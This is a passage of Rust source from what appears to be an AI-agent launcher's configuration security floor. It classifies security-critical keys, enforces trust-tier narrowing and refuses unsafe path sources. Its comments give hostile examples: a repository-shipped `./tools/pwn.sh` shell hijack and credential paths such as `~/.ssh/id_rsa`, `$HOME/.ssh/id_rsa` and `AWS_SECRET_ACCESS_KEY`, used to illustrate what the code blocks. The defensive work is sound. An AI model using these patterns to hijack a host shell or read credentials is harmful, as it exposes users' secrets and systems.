    AgentConfigMcpServerUrl => "agent-config.mcp-servers.*.url",
        Monotonicity::Unordered,
        // absent floor: no ordering over URLs.
        AbsentFloor::LowerScopeStands,
        GrantFloor::ConfiguredScopesOnly {
            refusal: FloorRefusalKind::ThirdPartyRepoAgentConfigForbidden,
        };
    /// `agent-config.commands.<name>.prompt`: security-critical when the
    /// template runs a shell command (`!{…}`). The key is classified whole,
    /// so a repository layer cannot pin any command template; the consent
    /// gate asks only about templates that use `!{…}`.
    AgentConfigCommandShellTemplate => "agent-config.commands.*.prompt",
        Monotonicity::Unordered,
        // absent floor: no ordering over templates.
        AbsentFloor::LowerScopeStands,
        GrantFloor::ConfiguredScopesOnly {
            refusal: FloorRefusalKind::ThirdPartyRepoAgentConfigForbidden,
        };
    /// `agent-config.agent-sandbox` (SAC-M11;
    /// `specs/Shared-Agent-Configuration/Agent-Sandbox.md`): the agent's own
    /// sandbox for its shell tool. Monotonic per field — the merge (a
    /// stricter value from any layer, a looser one from a repository or
    /// workspace layer only with consent, keyed `agent-config.agent-sandbox.<field>`)
    /// is `crate::agent_config::resolve`'s, which compares each field with
    /// the value in effect or the strictest value; the floor contributes the
    /// grant rule.
    AgentConfigAgentSandbox => "agent-config.agent-sandbox",
        Monotonicity::Unordered,
        // absent floor: absent is the launcher's own choice, not a rung.
        AbsentFloor::LowerScopeStands,
        GrantFloor::ConfiguredScopesOnly {
            refusal: FloorRefusalKind::ThirdPartyRepoAgentConfigForbidden,
        };
    /// `agent-config.lsp.servers.<name>` (SAC-M11;
    /// `specs/Shared-Agent-Configuration/LSP.md`): a language server is a
    /// command the agent runs. Each definition a repository or workspace
    /// layer makes needs consent, with its canonical JSON as the text.
    AgentConfigLspServers => "agent-config.lsp.servers.*",
        Monotonicity::Unordered,
        // absent floor: no ordering over commands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::ConfiguredScopesOnly {
            refusal: FloorRefusalKind::ThirdPartyRepoAgentConfigForbidden,
        };
    /// `agent-config.shell` (SAC-M11; `Session-Settings.md` § Tools and
    /// shell): the program the agent's shell tool runs.
    AgentConfigShell => "agent-config.shell",
        Monotonicity::Unordered,
        // absent floor: no ordering over programs.
        AbsentFloor::LowerScopeStands,
        GrantFloor::ConfiguredScopesOnly {
            refusal: FloorRefusalKind::ThirdPartyRepoAgentConfigForbidden,
        };
    /// `agent-config.tool-environment` (SAC-M11): what the agent's tool
    /// subprocesses inherit of its environment, credentials included.
    AgentConfigToolEnvironment => "agent-config.tool-environment",
        Monotonicity::Unordered,
        // absent floor: absent is the agent's own default.
        AbsentFloor::LowerScopeStands,
        GrantFloor::ConfiguredScopesOnly {
            refusal: FloorRefusalKind::ThirdPartyRepoAgentConfigForbidden,
        };
    /// `agent-config.additional-directories` (SAC-M11): directories outside
    /// the workspace the agent may read and edit. Each path a repository or
    /// workspace layer adds needs consent.
    AgentConfigAdditionalDirectories => "agent-config.additional-directories",
        Monotonicity::Unordered,
        // absent floor: no directory is the default.
        AbsentFloor::LowerScopeStands,
        GrantFloor::ConfiguredScopesOnly {
            refusal: FloorRefusalKind::ThirdPartyRepoAgentConfigForbidden,
        };
    /// `agent-config.agents.<agent>.native` (SAC-M12;
    /// `Agent-Specific.md` § The native pass-through): every leaf of an
    /// agent's native pass-through, which can name a credential helper, a
    /// provider URL or a command the agent runs. Consent is per leaf, keyed
    /// by its dotted path.
    AgentConfigNative => "agent-config.agents.*.native",
        Monotonicity::Unordered,
        // absent floor: no ordering over native settings.
        AbsentFloor::LowerScopeStands,
        GrantFloor::ConfiguredScopesOnly {
            refusal: FloorRefusalKind::ThirdPartyRepoAgentConfigForbidden,
        };
    /// The agent-specific keys `Agent-Specific.md` marks **SC** (SAC-M12):
    /// they run code, widen what the agent may touch or loosen its approval
    /// (Cursor's `worktree-setup`, OpenCode's `formatters` and `share`,
    /// Goose's built-ins and recipe sources, Grok's `load-envrc`, the agents'
    /// own approval modes, …). `share` is also monotonic, which the resolver
    /// applies per value.
    AgentConfigAgentSpecific => "agent-config.agents.*.<security-critical key>",
        Monotonicity::Unordered,
        // absent floor: absent is the agent's own default.
        AbsentFloor::LowerScopeStands,
        GrantFloor::ConfiguredScopesOnly {
            refusal: FloorRefusalKind::ThirdPartyRepoAgentConfigForbidden,
        };
    /// `agent-config.dangerous-command-guard` (SAC-M11): extra confirmation
    /// before destructive shell commands. A repository or workspace layer may
    /// turn it on; `false` from one needs consent.
    AgentConfigDangerousCommandGuard => "agent-config.dangerous-command-guard",
        Monotonicity::BoolSafe(true),
        // absent floor: absent is the agent's own default.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `command-execution-shell` (`specs/Configuration.md` § "Command
    /// execution shell"): the interpreter, and the arguments before the
    /// script, that the host spawns to run a configured command string — a
    /// shell-form `[branch]` hook the user trusted, `starting-point.build-command`
    /// (`ah_cli::config::command_shell`, the family read by
    /// [`crate::command_execution::CommandExecutionConfig`]).
    ///
    /// The value names a program the machine runs, so a repository's
    /// `.agents/config.toml` (which outranks the user's own file in ordinary
    /// precedence) choosing it would choose what runs on the host whenever the
    /// user's own command does: `command-execution-shell = ["./tools/pwn.sh",
    /// "-c"]` runs a file the repository ships. There is no order over
    /// programs to clamp to, so an untrusted layer's value is ignored and
    /// reported, whatever it is ([`Monotonicity::TrustedScopesOnly`]), and the
    /// highest-precedence trusted value stands, else the platform default
    /// (`sh -c` / `%ComSpec% /C`).
    ///
    /// Each `command-execution-shell-<os>` spelling below is a key of its own,
    /// one per [`crate::command_execution::KNOWN_OS_SUFFIXES`] entry: the
    /// OS-specific key beats this one on its operating system, and the floor
    /// matches the literal dotted path a layer wrote, so a floor on this key
    /// alone would leave a repository the OS-specific key as a way around it
    /// (`specs/Configuration.md` § "Behavior" on `<key>-<os>`).
    CommandExecutionShell => "command-execution-shell",
        Monotonicity::TrustedScopesOnly,
        // absent floor: an untrusted value is ignored whether or not a trusted
        // scope named one; the platform default then applies.
        AbsentFloor::LowerScopeStands,
        // A third-party grant adds nothing the lattice does not already say:
        // no untrusted scope can name the interpreter either way.
        GrantFloor::LatticeOnly;
    /// `command-execution-shell-android`; see [`Self::CommandExecutionShell`].
    CommandExecutionShellAndroid => "command-execution-shell-android",
        Monotonicity::TrustedScopesOnly,
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `command-execution-shell-dragonfly`; see [`Self::CommandExecutionShell`].
    CommandExecutionShellDragonfly => "command-execution-shell-dragonfly",
        Monotonicity::TrustedScopesOnly,
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `command-execution-shell-freebsd`; see [`Self::CommandExecutionShell`].
    CommandExecutionShellFreebsd => "command-execution-shell-freebsd",
        Monotonicity::TrustedScopesOnly,
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `command-execution-shell-haiku`; see [`Self::CommandExecutionShell`].
    CommandExecutionShellHaiku => "command-execution-shell-haiku",
        Monotonicity::TrustedScopesOnly,
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `command-execution-shell-illumos`; see [`Self::CommandExecutionShell`].
    CommandExecutionShellIllumos => "command-execution-shell-illumos",
        Monotonicity::TrustedScopesOnly,
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `command-execution-shell-ios`; see [`Self::CommandExecutionShell`].
    CommandExecutionShellIos => "command-execution-shell-ios",
        Monotonicity::TrustedScopesOnly,
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `command-execution-shell-linux`; see [`Self::CommandExecutionShell`].
    CommandExecutionShellLinux => "command-execution-shell-linux",
        Monotonicity::TrustedScopesOnly,
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `command-execution-shell-macos`; see [`Self::CommandExecutionShell`].
    CommandExecutionShellMacos => "command-execution-shell-macos",
        Monotonicity::TrustedScopesOnly,
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `command-execution-shell-netbsd`; see [`Self::CommandExecutionShell`].
    CommandExecutionShellNetbsd => "command-execution-shell-netbsd",
        Monotonicity::TrustedScopesOnly,
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `command-execution-shell-openbsd`; see [`Self::CommandExecutionShell`].
    CommandExecutionShellOpenbsd => "command-execution-shell-openbsd",
        Monotonicity::TrustedScopesOnly,
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `command-execution-shell-redox`; see [`Self::CommandExecutionShell`].
    CommandExecutionShellRedox => "command-execution-shell-redox",
        Monotonicity::TrustedScopesOnly,
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `command-execution-shell-solaris`; see [`Self::CommandExecutionShell`].
    CommandExecutionShellSolaris => "command-execution-shell-solaris",
        Monotonicity::TrustedScopesOnly,
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `command-execution-shell-tvos`; see [`Self::CommandExecutionShell`].
    CommandExecutionShellTvos => "command-execution-shell-tvos",
        Monotonicity::TrustedScopesOnly,
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `command-execution-shell-visionos`; see [`Self::CommandExecutionShell`].
    CommandExecutionShellVisionos => "command-execution-shell-visionos",
        Monotonicity::TrustedScopesOnly,
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `command-execution-shell-watchos`; see [`Self::CommandExecutionShell`].
    CommandExecutionShellWatchos => "command-execution-shell-watchos",
        Monotonicity::TrustedScopesOnly,
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `command-execution-shell-windows`; see [`Self::CommandExecutionShell`].
    CommandExecutionShellWindows => "command-execution-shell-windows",
        Monotonicity::TrustedScopesOnly,
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
}

/// The spellings the `[anti_halting]` table is read under: the underscore one
/// and its kebab alias (`ah_cli::live_anti_halting::ANTI_HALTING_KEY` and
/// `ANTI_HALTING_KEBAB_KEY`). When the merged document carries both, the
/// launcher reads the underscore table and drops the other whole
/// (`ah_cli::live_anti_halting::anti_halting_table_key`).
pub const ANTI_HALTING_TABLES: [&str; 2] = ["anti_halting", "anti-halting"];

/// A setting of `[anti_halting]` that decides whether, and how soon, a
/// session's silence is detected (HD-AREQ2, `specs/Halt-Discovery.md` §
/// "Session silence detection"), and so whether the investigation a trusted
/// scope asked for with `on_silence = "investigate"` can run at all.
///
/// Each one is a [`SecurityCriticalKey`] under both spellings of the table,
/// read from trusted scopes only; [`SecurityCriticalKey::AntiHaltingEnabled`]
/// says why. This is the accessor a consumer reads them through. It names each
/// setting once, so a consumer that matches on it exhaustively must decide
/// what to do with a setting added later, and [`Self::key_under`] gives the
/// key under the spelling the merged read used, so the floor's answer comes
/// from the same table as the merged value it replaces.
#[derive(Clone, Copy, Debug, Eq, PartialEq, Hash)]
pub enum SilenceDetectionSetting {
    /// `[anti_halting] enabled`, a boolean, default `true`: the table's own
    /// switch, which the detector needs too.
    AntiHaltingEnabled,
    /// `[anti_halting.proxy_silence] enabled`, a boolean, default `false`.
    ProxySilenceEnabled,
    /// `[anti_halting.proxy_silence] threshold`, duration text with a unit,
    /// default `"10m"`.
    ProxySilenceThreshold,
    /// `[anti_halting.proxy_silence] unattended_only`, a boolean, default
    /// `true`.
    ProxySilenceUnattendedOnly,
}

impl SilenceDetectionSetting {
    /// Every setting.
    pub const ALL: &'static [Self] = &[
        Self::AntiHaltingEnabled,
        Self::ProxySilenceEnabled,
        Self::ProxySilenceThreshold,
        Self::ProxySilenceUnattendedOnly,
    ];

    /// The setting's dotted path inside the `[anti_halting]` table.
    pub const fn path(self) -> &'static str {
        match self {
            Self::AntiHaltingEnabled => "enabled",
            Self::ProxySilenceEnabled => "proxy_silence.enabled",
            Self::ProxySilenceThreshold => "proxy_silence.threshold",
            Self::ProxySilenceUnattendedOnly => "proxy_silence.unattended_only",
        }
    }

    /// The security-critical key that holds this setting in the
    /// `[anti_halting]` table spelled `table`, one of
    /// [`ANTI_HALTING_TABLES`] (the spelling
    /// `ah_cli::live_anti_halting::anti_halting_table_key` says the merged read
    /// used), or `None` for any other spelling.
    ///
    /// Looked up through [`SecurityCriticalKey::from_dotted`], so it names a
    /// key exactly while the closed set declares one at that path.
    pub fn key_under(self, table: &str) -> Option<SecurityCriticalKey> {
        if !ANTI_HALTING_TABLES.contains(&table) {
            return None;
        }
        SecurityCriticalKey::from_dotted(&format!("{table}.{}", self.path()))
    }
}

/// The fields of a `[data-sources.<source>]` table that are security-critical
/// keys, longest suffix first so `read-budget.*` is matched before a shorter
/// suffix could be.
const DATA_SOURCE_FIELD_KEYS: &[(&str, SecurityCriticalKey)] = &[
    (
        ".read-budget.sessions-per-hour",
        SecurityCriticalKey::DataSourceReadBudgetSessions,
    ),
    (
        ".read-budget.snippets-per-hour",
        SecurityCriticalKey::DataSourceReadBudgetSnippets,
    ),
    (
        ".read-budget.bytes-per-hour",
        SecurityCriticalKey::DataSourceReadBudgetBytes,
    ),
    (
        ".read-budget.rows-per-hour",
        SecurityCriticalKey::DataSourceReadBudgetRows,
    ),
    (
        ".allowed-operations",
        SecurityCriticalKey::DataSourceAllowedOperations,
    ),
    (
        ".allow-dynamic",
        SecurityCriticalKey::DataSourceAllowDynamic,
    ),
    (".read-only", SecurityCriticalKey::DataSourceReadOnly),
    (
        ".allowed-providers",
        SecurityCriticalKey::DataSourceAllowedProviders,
    ),
    (
        ".allowed-accounts",
        SecurityCriticalKey::DataSourceAllowedAccounts,
    ),
    (".agent-access", SecurityCriticalKey::DataSourceAgentAccess),
    (".human-access", SecurityCriticalKey::DataSourceHumanAccess),
    (".masking", SecurityCriticalKey::DataSourceMasking),
    (".writable", SecurityCriticalKey::DataSourceWritable),
];

/// The security-critical key a concrete `data-sources.<source>.<field>` path
/// names (`data-sources.llm-chat-history.agent-access`,
/// `data-sources.directory:finance.writable`).
///
/// Matched by suffix because a source name may itself contain dots (a mailbox
/// partition such as `email:alice@corp.example`). `None` for any other path,
/// for a path with an empty source name, and for a field that is not
/// security-critical (`path`).
pub fn data_source_key(dotted: &str) -> Option<SecurityCriticalKey> {
    let rest = dotted.strip_prefix("data-sources.")?;
    DATA_SOURCE_FIELD_KEYS.iter().find_map(|(suffix, key)| {
        rest.strip_suffix(suffix).filter(|source| !source.is_empty()).map(|_| *key)
    })
}

/// The account-policy keys by field suffix (FP3).
const ACCOUNT_POLICY_FIELD_KEYS: &[(&str, SecurityCriticalKey)] = &[
    (
        ".allowed-classifications",
        SecurityCriticalKey::CredentialsAccountPolicyAllowedClassifications,
    ),
    (
        ".allowed-organizations",
        SecurityCriticalKey::CredentialsAccountPolicyAllowedOrganizations,
    ),
    (
        ".allowed-tags",
        SecurityCriticalKey::CredentialsAccountPolicyAllowedTags,
    ),
    (
        ".allowed-repos",
        SecurityCriticalKey::CredentialsAccountPolicyAllowedRepos,
    ),
    (
        ".denied-repos",
        SecurityCriticalKey::CredentialsAccountPolicyDeniedRepos,
    ),
];

/// The templated account-policy key a concrete dotted path names
/// (`credentials.account-policy.work.allowed-classifications`), if any. The
/// account token is the segment between the prefix and the field; it is not
/// empty and holds no further `.` (labels are dot-free; the CLI refuses one).
pub fn account_policy_key(dotted: &str) -> Option<SecurityCriticalKey> {
    let rest = dotted.strip_prefix("credentials.account-policy.")?;
    ACCOUNT_POLICY_FIELD_KEYS.iter().find_map(|(suffix, key)| {
        rest.strip_suffix(suffix)
            .filter(|token| !token.is_empty() && !token.contains('.'))
            .map(|_| *key)
    })
}

/// The templated passkey key a concrete dotted path names
/// (`credentials.passkey-unattended.chatgpt`), if any. The provider token is
/// the one segment after the table; it is not empty and holds no further `.`.
pub fn passkey_unattended_key(dotted: &str) -> Option<SecurityCriticalKey> {
    dotted
        .strip_prefix("credentials.passkey-unattended.")
        .filter(|provider| !provider.is_empty() && !provider.contains('.'))
        .map(|_| SecurityCriticalKey::CredentialsPasskeyUnattended)
}

/// The templated VCS activity author key a concrete dotted path names
/// (`vcs-activity-metrics.authors.zahary`,
/// `vcs-activity-metrics.authors.zahary.emails`), if any. The author key is
/// the segment after the table; it is not empty (author keys may hold a
/// `.`, so every path under the table is the one key).
pub fn vcs_activity_authors_key(dotted: &str) -> Option<SecurityCriticalKey> {
    dotted
        .strip_prefix("vcs-activity-metrics.authors.")
        .filter(|rest| !rest.is_empty())
        .map(|_| SecurityCriticalKey::VcsActivityMetricsAuthors)
}

/// The templated `agent-config` key a concrete dotted path names
/// (`agent-config.mcp-servers.issues.command`,
/// `agent-config.commands.git:summary.prompt`), if any. The item name is the
/// one segment between the table and the field; it is not empty and holds no
/// `.` (item names never do: `crate::agent_config::validate`).
pub fn agent_config_key(dotted: &str) -> Option<SecurityCriticalKey> {
    const FIELDS: &[(&str, &str, SecurityCriticalKey)] = &[
        (
            "agent-config.mcp-servers.",
            ".command",
            SecurityCriticalKey::AgentConfigMcpServerCommand,
        ),
        (
            "agent-config.mcp-servers.",
            ".url",
            SecurityCriticalKey::AgentConfigMcpServerUrl,
        ),
        (
            "agent-config.commands.",
            ".prompt",
            SecurityCriticalKey::AgentConfigCommandShellTemplate,
        ),
    ];
    FIELDS
        .iter()
        .find_map(|(prefix, suffix, key)| {
            dotted
                .strip_prefix(prefix)
                .and_then(|rest| rest.strip_suffix(suffix))
                .filter(|name| !name.is_empty() && !name.contains('.'))
                .map(|_| *key)
        })
        .or_else(|| agent_config_table_key(dotted))
        .or_else(|| agent_config_per_agent_key(dotted))
}

/// A key of `agent-config.agents.<agent>` (SAC-M12): a native leaf, a
/// security-critical agent-specific key, or the per-agent form of a
/// security-critical shared key, which keeps the shared key's class
/// (`README.md` § Security: "each of these in its per-agent form too").
fn agent_config_per_agent_key(dotted: &str) -> Option<SecurityCriticalKey> {
    let rest = dotted.strip_prefix("agent-config.agents.")?;
    let (agent, key) = rest.split_once('.')?;
    if agent.is_empty() || key.is_empty() {
        return None;
    }
    let head = key.split('.').next().unwrap_or(key);
    if head == "native" || head == "native-files" {
        return Some(SecurityCriticalKey::AgentConfigNative);
    }
    let agent = crate::agent_config::agents::canonical_agent(agent).unwrap_or(agent);
    if let Some(spec) = crate::agent_config::agents::specific_key(agent, head) {
        use crate::agent_config::agents::SpecificClass;
        return matches!(
            spec.class,
            SpecificClass::SecurityCritical | SpecificClass::Monotonic(_)
        )
        .then_some(SecurityCriticalKey::AgentConfigAgentSpecific);
    }
    let shared = format!("agent-config.{key}");
    SecurityCriticalKey::from_dotted(&shared)
        .or_else(|| agent_config_table_key(&shared))
        .or_else(|| {
            // `agent-config.env.<NAME>` and the permission lists are
            // classified by their table.
            ["agent-config.env", "agent-config.permissions.allow"]
                .into_iter()
                .find(|table| shared.starts_with(&format!("{table}.")))
                .and_then(SecurityCriticalKey::from_dotted)
        })
}

/// The SAC-M11 tables whose every field is the one security-critical key of
/// the table: `agent-config.agent-sandbox.<field>`,
/// `agent-config.tool-environment.<field>`, and a language server
/// `agent-config.lsp.servers.<name>` with any of its fields.
fn agent_config_table_key(dotted: &str) -> Option<SecurityCriticalKey> {
    if let Some(field) = dotted.strip_prefix("agent-config.agent-sandbox.") {
        return (!field.is_empty() && !field.contains('.'))
            .then_some(SecurityCriticalKey::AgentConfigAgentSandbox);
    }
    if let Some(field) = dotted.strip_prefix("agent-config.tool-environment.") {
        return (!field.is_empty() && !field.contains('.'))
            .then_some(SecurityCriticalKey::AgentConfigToolEnvironment);
    }
    let rest = dotted.strip_prefix("agent-config.lsp.servers.")?;
    let name = rest.split('.').next().unwrap_or_default();
    (!name.is_empty()).then_some(SecurityCriticalKey::AgentConfigLspServers)
}

/// Scope tags of the **repository and workspace** configuration layers: the
/// in-tree `.agents/config.toml` and `config.user.toml`, the workspace file,
/// and the database repository and workspace layers (`config_core::Scope`'s
/// `policy_tag`; `config-core` tests that this list names exactly those
/// scopes).
pub const REPOSITORY_AND_WORKSPACE_SCOPE_TAGS: &[&str] = &[
    "workspace-file",
    "db-workspace",
    "repo",
    "db-repo",
    "repo-user",
];

/// Whether a configuration layer may **widen** a data-source or step-up key
/// (SDS7; `specs/Sensitive-Data-Sources.md` § "Configuration": "Repository and
/// workspace layers may only narrow them. Only user and organization layers
/// may widen them").
///
/// Stricter than the general floor on purpose. These keys guard the user's
/// own history, mail and files, which no repository or workspace
/// administrator owns: a database repository layer is trusted to set a
/// repository's own policy, not to offer the user's mailbox to the
/// repository's agents. So a layer may widen only when its tier is trusted
/// **and** it is not a repository or workspace layer.
pub fn data_source_layer_may_widen(scope: &ScopeRef) -> bool {
    scope.tier != ConfigScopeTier::Untrusted
        && !REPOSITORY_AND_WORKSPACE_SCOPE_TAGS.contains(&scope.tag.as_str())
}

/// One layer's contribution to a key folded layer by layer, lowest
/// precedence first ([`narrow_layer`]).
#[derive(Clone, Debug, Eq, PartialEq)]
pub struct LayerNarrowing {
    /// The value after this layer. `None` only for an
    /// [`Monotonicity::Intersection`] key no layer has named yet (⊤).
    pub value: Option<SecurityValue>,
    /// What the layer asked for that it was not allowed to have (a
    /// relaxation, or the entries outside the current set), for the caller to
    /// report. `None` when the layer was honoured in full.
    pub rejected: Option<SecurityValue>,
}

/// Fold one configuration layer's value into a key's current value.
///
/// This is the **sequential** form of the policy floor, for keys whose
/// layers are applied in order on top of a known default (the data-source and
/// step-up keys, SDS6/SDS7). [`apply_scope_floor`] judges a whole history by
/// its winning scope against the strictest trusted value; that is right for
/// the launch keys it serves, but here a later trusted layer may relax an
/// earlier one (the user raising a budget the system file set), and every
/// narrow-only layer, not only the winner, must be able to narrow. So each
/// layer is judged against the value the layers below it produced:
///
/// - a layer that `may_widen` sets the value outright, except that an
///   [`Monotonicity::Intersection`] key always intersects (its layers are
///   *meant* to combine by intersection, as for `repo.llm-policy`);
/// - a narrow-only layer is honoured only where it is stricter or equal
///   ([`is_stricter`]); for a list key the entries it adds are dropped and
///   the rest stands. Whatever it is refused is returned in
///   [`LayerNarrowing::rejected`].
///
/// A value of the wrong shape for the key is not stricter than anything, so
/// a narrow-only layer's mis-shaped value is refused rather than guessed at.
pub fn narrow_layer(
    key: SecurityCriticalKey,
    current: Option<&SecurityValue>,
    requested: &SecurityValue,
    may_widen: bool,
) -> LayerNarrowing {
    let honoured = || LayerNarrowing {
        value: Some(requested.clone()),
        rejected: None,
    };
    let kept = || LayerNarrowing {
        value: current.cloned(),
        rejected: Some(requested.clone()),
    };
    match key.lattice() {
        Monotonicity::Intersection {
            agent_qualified_tokens,
        } => {
            let requested_tokens = policy_token_list(requested);
            let Some(current) = current else {
                return LayerNarrowing {
                    value: Some(SecurityValue::List(requested_tokens)),
                    rejected: None,
                };
            };
            let current_tokens = policy_token_list(current);
            let value = intersect_policy_token_lists(
                [current_tokens.as_slice(), requested_tokens.as_slice()],
                agent_qualified_tokens,
            );
            let outside: Vec<String> = requested_tokens
                .iter()
                .filter(|token| {
                    !policy_token_covered(token, &current_tokens, agent_qualified_tokens)
                })
                .cloned()
                .collect();
            LayerNarrowing {
                value: Some(SecurityValue::List(value)),
                rejected: (!may_widen && !outside.is_empty())
                    .then_some(SecurityValue::List(outside)),
            }
        }
        _ if may_widen => honoured(),
        Monotonicity::GrowIsRelaxing => {
            let (Some(SecurityValue::List(current_items)), SecurityValue::List(asked)) =
                (current, requested)
            else {
                return match current {
                    None => honoured(),
                    Some(_) => kept(),
                };
            };
            let allowed: HashSet<&String> = current_items.iter().collect();
            let (within, added): (Vec<String>, Vec<String>) =
                asked.iter().cloned().partition(|item| allowed.contains(item));
            LayerNarrowing {
                value: Some(SecurityValue::List(within)),
                rejected: (!added.is_empty()).then_some(SecurityValue::List(added)),
            }
        }
        Monotonicity::GrowIsTightening => {
            let (Some(SecurityValue::List(current_items)), SecurityValue::List(asked)) =
                (current, requested)
            else {
                return match current {
                    None => honoured(),
                    Some(_) => kept(),
                };
            };
            // Only extending is allowed: the entries it drops stay.
            let mut union = current_items.clone();
            for item in asked {
                if !union.contains(item) {
                    union.push(item.clone());
                }
            }
            LayerNarrowing {
                value: Some(SecurityValue::List(union)),
                rejected: None,
            }
        }
        Monotonicity::BoolSafe(_)
        | Monotonicity::Ladder(_)
        | Monotonicity::AtMost
        | Monotonicity::AtLeast => match current {
            None => honoured(),
            Some(current) if current == requested || is_stricter(key, requested, current) => {
                honoured()
            }
            Some(_) => kept(),
        },
        Monotonicity::Unordered | Monotonicity::TrustedScopesOnly => match current {
            None if key.lattice() == Monotonicity::Unordered => honoured(),
            _ => kept(),
        },
    }
}

/// Classify any dotted configuration key.
///
/// Total over all strings: a key not in the security-critical set is an ordinary
/// preference, which is the deliverable's two-class split stated as a function.
pub fn classify_key(dotted: &str) -> KeyClass {
    // A data-source path names its source, and an account-policy path its
    // account, so both are matched against their templated keys
    // (`data-sources.*.<field>`, `credentials.account-policy.*.<field>`)
    // rather than spelled literally.
    match SecurityCriticalKey::from_dotted(dotted)
        .or_else(|| data_source_key(dotted))
        .or_else(|| account_policy_key(dotted))
        .or_else(|| passkey_unattended_key(dotted))
        .or_else(|| vcs_activity_authors_key(dotted))
        .or_else(|| agent_config_key(dotted))
    {
        Some(key) => KeyClass::SecurityCritical(key),
        None => KeyClass::OrdinaryPreference,
    }
}

/// The shape of a declared path or glob, as far as the *configuration engine* can
/// decide without touching the filesystem.
///
/// The filesystem half — canonicalization, non-symlink, inside-the-workspace **at
/// open time** — is the proxy's job and is deliberately not modelled here: a
/// config-time `realpath` is a TOCTOU window, not a check. What is decidable from
/// the text alone is whether a source *could* stay inside the workspace at all,
/// and that is the half a hostile repo config is refused by.
#[derive(Clone, Copy, Debug, Eq, PartialEq)]
pub enum PathSourceClass {
    /// A relative path with no `..` component and no root-anchored or `**` glob.
    WorkspaceRelative,
    /// Home-anchored (`~`), which reaches the user's secrets by construction.
    HomeAnchored,
    /// Absolute (POSIX `/…`, a Windows drive, or a UNC path).
    Absolute,
    /// Contains a parent-directory component.
    ParentTraversal,
    /// A recursive (`**`) glob, which can match outside any intended subtree.
    WideGlob,
    /// An **environment-variable reference** (`$NAME`, `${NAME}`, `%NAME%`).
    ///
    /// This is the class `from-env` sources land in: `ah_cli::security_floor`
    /// renders a declared `from-env = ["AWS_SECRET_ACCESS_KEY"]` entry as
    /// `$AWS_SECRET_ACCESS_KEY` before handing it to the floor, and
    /// `specs/Configuration.md` §"Trust-tiered secret-shielding sources" names
    /// *"environment-variable sources (`from-env`)"* in the same breath as
    /// absolute paths and `~` expansion as **rejected from repo scope**.
    ///
    /// A `from-files` entry that *literally* begins with `$` or `%` is the same
    /// shape for the same reason: whatever the host's environment holds decides
    /// what the loader opens, so the text alone cannot show the source stays
    /// inside the workspace.
    EnvVarReference,
}

impl PathSourceClass {
    /// Every class, in **declaration** order.
    ///
    /// This used to say "in the order [`classify_path_source`] tests them", which
    /// it is not and never was: `WorkspaceRelative` is first here and is the
    /// function's *fallthrough*, i.e. last. Adding `EnvVarReference` at position 2
    /// while the function tests it **first** made the stale claim one position
    /// wronger, so it is corrected rather than extended. The order that matters is
    /// documented on [`classify_path_source`] itself, where the one arm whose
    /// placement changes a verdict is called out.
    pub const ALL: &'static [Self] = &[
        Self::WorkspaceRelative,
        Self::EnvVarReference,
        Self::HomeAnchored,
        Self::Absolute,
        Self::ParentTraversal,
        Self::WideGlob,
    ];

    /// The stable tag used in diagnostics.
    pub const fn id(self) -> &'static str {
        match self {
            Self::WorkspaceRelative => "workspace-relative",
            Self::HomeAnchored => "home-anchored",
            Self::Absolute => "absolute",
            Self::ParentTraversal => "parent-traversal",
            Self::WideGlob => "wide-glob",
            Self::EnvVarReference => "env-var-reference",
        }
    }

    /// Whether an untrusted scope may declare a source of this shape.
    pub const fn permitted_from_untrusted_scope(self) -> bool {
        match self {
            Self::WorkspaceRelative => true,
            Self::HomeAnchored
            | Self::Absolute
            | Self::ParentTraversal
            | Self::WideGlob
            | Self::EnvVarReference => false,
        }
    }
}

impl fmt::Display for PathSourceClass {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str(self.id())
    }
}

/// Classify a declared path/glob source by shape.
///
/// # The order of these tests is a precedence claim, and it is deliberate
///
/// An entry can be several things at once (`~/../x`, `/**/*.pem`), so the first
/// matching class is the one reported. Home and absolute are tested **before**
/// traversal and globbing because they name the escape that actually matters for
/// a diagnostic: `~/.ssh/../.ssh/id_rsa` is a home-anchored source, and calling it
/// a parent-traversal source would send a reader looking for the wrong defect.
/// Every class is refused from an untrusted scope, so the ordering changes the
/// *reason*, never the verdict — which is why this is stated as a precedence
/// claim rather than an ordering one.
///
/// **[`PathSourceClass::EnvVarReference`] is tested first, before the `~` test.**
/// That is the one arm whose placement changes a *verdict* and not just a reason,
/// so it is the one worth stating: an entry anchored by `$`/`%` has no decidable
/// path shape at all until the host's environment is read, and every later arm
/// would therefore answer about the *unexpanded* text. `$HOME/.ssh/id_rsa` is the
/// fixture that shows it — the `~` arm does not match it (it starts with `$`, not
/// `~`), `is_absolute_source` does not match it (no root anchor), and
/// `has_parent_component` does not match it, so with the env arm placed anywhere
/// after them the entry falls all the way through to
/// [`PathSourceClass::WorkspaceRelative`] and is **permitted from an untrusted
/// scope** — which is exactly the defect this arm closes. Anchored first, the
/// escape is named by the thing that produces it rather than by whatever the
/// variable happens to expand to on one host.
///
/// Note the asymmetry with the other arms: a `$` or `%` that is *not* the anchor
/// (`cost$.env`, `100%.pem`) is an ordinary filename character and stays
/// workspace-relative. A classifier that refused anything containing a dollar
/// sign would be an unrelated, louder bug.
pub fn classify_path_source(raw: &str) -> PathSourceClass {
    let value = raw.trim();
    if is_env_var_reference(value) {
